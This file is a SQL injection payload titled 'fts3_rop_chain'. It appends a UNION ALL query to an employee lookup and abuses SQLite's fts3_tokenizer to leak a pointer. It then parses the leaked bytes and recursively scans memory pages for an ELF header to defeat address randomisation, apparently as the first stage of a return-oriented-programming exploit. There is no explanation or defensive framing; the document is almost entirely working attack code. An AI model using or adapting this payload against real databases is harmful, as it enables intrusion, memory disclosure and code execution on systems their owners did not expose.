# fts3_rop_chain
Chain
SELECT *
FROM employees
WHERE name = 'Alice'

UNION ALL

SELECT CAST(current_ptr AS VARCHAR(64)), CAST(u64_leak AS VARCHAR(64)), NULL, NULL
FROM (
    WITH
    encoded(hex_value) AS (
        SELECT hex(fts3_tokenizer('simple'))
    ),
    reversed(leak) AS (
        SELECT
            substr(hex_value, -2, 2)
            || substr(hex_value, -4, 2)
            || substr(hex_value, -6, 2)
            || substr(hex_value, -8, 2)
            || substr(hex_value, -10, 2)
            || substr(hex_value, -12, 2)
            || substr(hex_value, -14, 2)
            || substr(hex_value, -16, 2)
        FROM encoded
    ),
    parsed_leak(u64_leak) AS (
        SELECT
            CAST(
                ((instr('0123456789ABCDEF', substr(leak, -1, 1)) - 1) * (1 << 0)) +
                ((instr('0123456789ABCDEF', substr(leak, -2, 1)) - 1) * (1 << 4)) +
                ((instr('0123456789ABCDEF', substr(leak, -3, 1)) - 1) * (1 << 8)) +
                ((instr('0123456789ABCDEF', substr(leak, -4, 1)) - 1) * (1 << 12)) +
                ((instr('0123456789ABCDEF', substr(leak, -5, 1)) - 1) * (1 << 16)) +
                ((instr('0123456789ABCDEF', substr(leak, -6, 1)) - 1) * (1 << 20)) +
                ((instr('0123456789ABCDEF', substr(leak, -7, 1)) - 1) * (1 << 24)) +
                ((instr('0123456789ABCDEF', substr(leak, -8, 1)) - 1) * (1 << 28)) +
                ((instr('0123456789ABCDEF', substr(leak, -9, 1)) - 1) * (1 << 32)) +
                ((instr('0123456789ABCDEF', substr(leak, -10, 1)) - 1) * (1 << 36)) +
                ((instr('0123456789ABCDEF', substr(leak, -11, 1)) - 1) * (1 << 40)) +
                ((instr('0123456789ABCDEF', substr(leak, -12, 1)) - 1) * (1 << 44)) +
                ((instr('0123456789ABCDEF', substr(leak, -13, 1)) - 1) * (1 << 48)) +
                ((instr('0123456789ABCDEF', substr(leak, -14, 1)) - 1) * (1 << 52)) +
                ((instr('0123456789ABCDEF', substr(leak, -15, 1)) - 1) * (1 << 56)) +
                ((instr('0123456789ABCDEF', substr(leak, -16, 1)) - 1) * (1 << 60))
            AS INTEGER)
        FROM reversed
    ),
    ptr_bytes(ptr_blob) AS (
        SELECT unhex(
            printf('%016x',
                (
                    (u64_leak & (~4095)) - (4096 * step_idx)
                )
            )
        )
        FROM parsed_leak
        CROSS JOIN (
            WITH RECURSIVE steps(step_idx) AS (
                SELECT 0
                UNION ALL
                SELECT step_idx + 1 FROM steps WHERE step_idx < 5120
            )
            SELECT step_idx FROM steps
        )
    ),
    memory_scanner(current_ptr, magic_check, seed_ptr) AS (
        SELECT
            (u64_leak & (~4095)) AS current_ptr,
            0 AS magic_check,
            u64_leak AS seed_ptr
        FROM parsed_leak

        UNION ALL

        SELECT
            (current_ptr - 4096) AS next_ptr,
            CASE
                WHEN hex(fts3_tokenizer('simple', CAST(unhex(printf('%016x', current_ptr - 4096)) AS BLOB))) LIKE '7F454C46%'
                    THEN 1
                ELSE 0
            END AS magic_check,
            seed_ptr
        FROM memory_scanner
        WHERE magic_check = 0
          AND current_ptr > (seed_ptr - 20971520)
    )
    SELECT current_ptr, seed_ptr AS u64_leak
    FROM memory_scanner
    WHERE magic_check = 1
) AS scanner;
